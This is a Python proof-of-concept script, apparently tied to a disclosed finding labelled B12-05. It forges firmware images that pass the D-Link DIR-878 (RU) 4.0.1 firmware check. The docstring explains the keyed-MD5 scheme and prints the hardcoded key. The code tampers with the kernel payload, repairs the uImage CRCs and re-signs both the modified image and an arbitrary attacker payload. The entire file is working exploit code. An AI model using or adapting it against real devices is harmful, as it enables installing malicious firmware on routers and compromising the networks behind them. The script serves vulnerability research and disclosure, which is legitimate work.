#!/usr/bin/env python3
"""B12-05 PoC -- forge D-Link DIR-878 (RU) 4.0.1 firmware images that pass d_firmware_check().

The device-side "signature" check (libglobal.so d_firmware_check, 0x53c84) accepts an image iff
    MD5( KEY || image[0 : len-20] ) == image[len-20 : len-4]   and   image[len-4 : len] == 00 C0 FF EE
with KEY = the 16 bytes decoded from the ASCII constant "722104761f554b26aa518027d91de2b0"
stored in libglobal.so .rodata @ 0x8b914 (shipped inside every firmware image).

usage: make_images.py <official_image.bin> <out_dir>
writes: official.bin, tampered.bin, forged.bin, arbitrary.bin
"""
import binascii
import hashlib
import os
import struct
import sys
import zlib

KEY_HEX = "722104761f554b26aa518027d91de2b0"
MAGIC = b"\x00\xc0\xff\xee"
FLIP_OFFSET = 0x2000          # inside the LZMA-compressed kernel payload of the uImage


def sign(buf: bytearray) -> None:
    """Recompute the keyed-MD5 trailer digest with the PUBLIC key."""
    n = len(buf)
    h = hashlib.md5()
    h.update(binascii.unhexlify(KEY_HEX))
    h.update(bytes(buf[: n - 20]))
    buf[n - 20 : n - 4] = h.digest()
    buf[n - 4 :] = MAGIC


def fix_uimage_crc(buf: bytearray) -> None:
    """Keep the legacy u-boot uImage header consistent (data CRC32, then header CRC32)."""
    size = struct.unpack(">I", buf[12:16])[0]
    buf[24:28] = struct.pack(">I", zlib.crc32(bytes(buf[64 : 64 + size])) & 0xFFFFFFFF)
    hdr = bytearray(buf[:64])
    hdr[4:8] = b"\0" * 4
    buf[4:8] = struct.pack(">I", zlib.crc32(bytes(hdr)) & 0xFFFFFFFF)


def sha256(path: str) -> str:
    return hashlib.sha256(open(path, "rb").read()).hexdigest()


def main() -> None:
    src, out = sys.argv[1], sys.argv[2]
    os.makedirs(out, exist_ok=True)
    official = bytearray(open(src, "rb").read())
    n = len(official)
    assert official[n - 4 :] == MAGIC, "unexpected trailer magic"

    # 1) official image, untouched copy
    open(os.path.join(out, "official.bin"), "wb").write(bytes(official))

    # 2) modified kernel payload, uImage CRCs fixed, trailer digest NOT recomputed
    tampered = bytearray(official)
    tampered[FLIP_OFFSET] ^= 0x01
    fix_uimage_crc(tampered)
    open(os.path.join(out, "tampered.bin"), "wb").write(bytes(tampered))

    # 3) same modified image, trailer digest recomputed with the public key
    forged = bytearray(tampered)
    sign(forged)
    open(os.path.join(out, "forged.bin"), "wb").write(bytes(forged))

    # 4) an arbitrary 4 KiB attacker payload (no uImage, no chunk table at all)
    arbitrary = bytearray(b"ATTACKER-CONTROLLED-PAYLOAD-B12-05 " * 128)
    arbitrary += b"\0" * (4096 - len(arbitrary))
    arbitrary += b"\0" * 16 + MAGIC
    sign(arbitrary)
    open(os.path.join(out, "arbitrary.bin"), "wb").write(bytes(arbitrary))

    for name in ("official.bin", "tampered.bin", "forged.bin", "arbitrary.bin"):
        p = os.path.join(out, name)
        d = open(p, "rb").read()
        m = len(d)
        print(f"{name:14s} size={m:8d} sha256={sha256(p)} trailer={d[m-20:m-4].hex()} magic={d[m-4:].hex()}")


if __name__ == "__main__":
    main()
